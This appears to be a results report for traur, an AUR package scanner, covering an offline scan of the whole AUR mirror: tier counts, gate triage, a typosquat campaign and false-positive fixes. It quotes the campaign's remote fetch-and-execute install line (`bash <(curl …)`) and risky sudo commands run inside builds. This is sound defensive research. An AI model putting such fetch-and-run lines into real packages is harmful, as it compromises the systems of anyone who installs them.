# Whole-AUR baseline, December 2026

Every package branch of the archlinux/aur GitHub mirror (173,794 package bases,
cloned 2026-12-06) scanned offline with `traur scan --dir` at the branch head,
with traur 0.7.0, 0.8.0 and 0.8.1. The mirror keeps branches of deleted packages; the
AUR's `pkgbase.gz` of the same day splits them into **121,559 live** and
**52,235 deleted** package bases.

Offline means no AUR metadata, comments or GitHub lookups: the verdicts come
from the PKGBUILD, install scripts, committed files and the head commit only.
Packages whose name is on the published Atomic Arch compromise list
(`B-MALICIOUS-LIST`, name match only) are counted separately.

## Live packages (119,744 not on the list)

| Tier | 0.7.0 | 0.8.0 | 0.8.1 |
|---|---|---|---|
| MALICIOUS | 811 (0.68%) | 416 (0.35%) | **337 (0.28%)** |
| DANGEROUS (asks, does not block) | - | - | 79 (0.07%) |
| SKETCHY / SUSPICIOUS | 1,069 | 1,048 | 1,048 |
| OK | 5,435 | 5,503 | 5,503 |
| TRUSTED | 112,429 | 112,777 | 112,777 |

0.8.1 moves risky-but-visible gates to DANGEROUS when nothing else fired:
`P-INSTALL-TOPLEVEL-CODE` 44, `SA-SUDO-IN-BUILD` (sudo of a system command) 24,
`SA-GLOBAL-PKG-INSTALL` 11. `sudo` running the package's own code stays
`SA-PRIV-ESC-IN-BUILD` (MALICIOUS).

Gates still firing on live packages in 0.8.0:

| Gate | Count | Triage (sampled) |
|---|---|---|
| `P-INSTALL-TOPLEVEL-CODE` | 96 | commands outside install functions (`cat`, `pacman`, `loginctl`, `sudo`): runs whenever pacman loads the scriptlet |
| `SA-PRIV-ESC-IN-BUILD` | 69 | real `sudo` in `build()`/`package()` (`sudo rm -rf /opt/gcc-11`, `sudo curl … -o /usr/share/…`); broken packaging that an AUR helper's cached sudo makes dangerous |
| `SA-OBFUSCATED-COMMAND` | 56 | mixed; mostly string operations on non-makepkg variables in command names |
| `SA-GLOBAL-PKG-INSTALL` | 33 | `npm -g` / `pip --user` / `gem install` into the system or home during the build |
| `P-PKG-MANAGER-AT-INSTALL` | 27 | `pip`/`npm` as root at install time (e.g. comfyui installing torch into its venv) |
| other gates | 135 | each under 20 |

Most remaining firings are packages that really do something the gate exists
for (root in the build, network installs as root) without malice. Since 0.8.1
the plain-sight ones are DANGEROUS and ask; the rest stay MALICIOUS and
`traur allow <pkg>` overrides after review.

### Compromise list

1,815 **live** packages match the Atomic Arch list by name. Most were cleaned
after the incident, so a name match blocks the current, clean revision too.

## Deleted packages (52,235)

910 reach a gate without the list (0.8.1: 807 MALICIOUS, 103 DANGEROUS). 400 of them are one campaign: AUR-helper
and browser typosquats whose `.install` runs
`bash <(curl web.archive.org/…gitflic.ru/project/hellscripter/…)` at top level
(B16 in `docs/research/aur-incidents-2026.md`). All 400 are caught by content
(`IS-SA-SUBST-DOWNLOAD-EXEC`), none were on the compromise list. The mirror does
not keep the malicious revisions of Atomic Arch packages (their branches end at
the cleaned state), so no further payloads could be recovered from it.

## What 0.8.0 changed

False-positive fixes found by this sweep, each with a regression test:

- committed helpers: `eval`/`exec` gates only when its input comes from a
  download or decode (assignments followed), not `re.compile(` / `json.load(`
  / Chromium DEPS conditions (16 electron packages);
- constants are not substituted inside single quotes or after `\$`;
- credential paths match path components, not host names (`ftp.mozilla.org`);
- `cp`/`mv`/`install`/`ln` write only their destination;
- a committed shell script the build never runs is not "sudo during makepkg";
- escaped spaces or punctuation in a file name are not obfuscation;
- the `op=$1; shift; $op "$@"` proto.install dispatcher, text transforms
  (`tr`, `basename`) and calls to the script's own functions are not top-level
  code (186 packages);
- string operations on makepkg variables inside a path
  (`./${pkgname%-bin}-1.0.AppImage`) and array expansions (`"${cmd[@]}"`) are
  not obfuscation;
- `-bin` packages building another org's library with `make` keep the
  non-gating org-mismatch signal; running a script from it still gates.

## Reproduce

```bash
git clone --mirror https://github.com/archlinux/aur.git aur.git   # ~2.5 GB
git -C aur.git for-each-ref --format='%(refname:short)' refs/heads | grep -vx main |
  xargs -P16 -n1 sh -c 'd=work/$1; mkdir -p "$d"; git -C aur.git archive "$1" | tar -x -C "$d";
    traur scan --dir "$d" --json; rm -rf "$d"' _
curl -s https://aur.archlinux.org/pkgbase.gz | gunzip > live.txt
```
